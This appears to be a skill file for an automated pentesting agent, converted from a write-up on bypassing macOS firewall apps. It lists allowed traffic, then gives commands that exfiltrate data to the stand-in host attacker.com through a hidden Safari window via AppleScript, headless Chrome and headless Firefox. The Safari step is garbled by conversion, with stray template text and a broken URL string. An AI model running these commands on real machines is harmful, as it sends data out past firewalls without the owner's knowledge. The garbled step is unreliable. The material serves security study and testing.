---
id: challenge-macos-bypassing-firewalls-2be93c
name: macOS Bypassing Firewalls
description: The following techniques were found working in some macOS firewall apps.
category: misc
triggers: [macos bypassing firewalls, networking, unknown, macos, bypassing, firewalls]
tools: [curl, whois]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: shishirsub10-hacktricks-90fa256d2b34
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# macOS Bypassing Firewalls

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-90fa256d2b34.json` (`TECH-BF0DEACD42803802`)
**Source validation:** `imported`

## When to use

- macOS Bypassing Firewalls
- networking
- Unknown

## Steps

### 1. Check allowed traffic

Knowing the allowed traffic will help you identify potentially whitelisted domains or which applications are allowed to access them

```bash
lsof -i TCP -sTCP:ESTABLISHED
```

### 2. Via Browser apps

oascript Google Chrome {% code overflow="wrap" %} Firefox Safari Documented artifact: tell application "Safari" run tell application "Finder" to set visible of process "Safari" to false make new document set the URL of document 1 to "https://attacker.com?data=data%20to%20exfil end tell

### 3. Via Browser apps (command 2)

oascript Google Chrome {% code overflow="wrap" %} Firefox Safari

```bash
"Google Chrome" --crash-dumps-dir=/tmp --headless "https://attacker.com?data=data%20to%20exfil"
```

### 4. Via Browser apps (command 3)

oascript Google Chrome {% code overflow="wrap" %} Firefox Safari

```bash
firefox-bin --headless "https://attacker.com?data=data%20to%20exfil"
```

## Placeholders to review

`ESTABLISHED`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
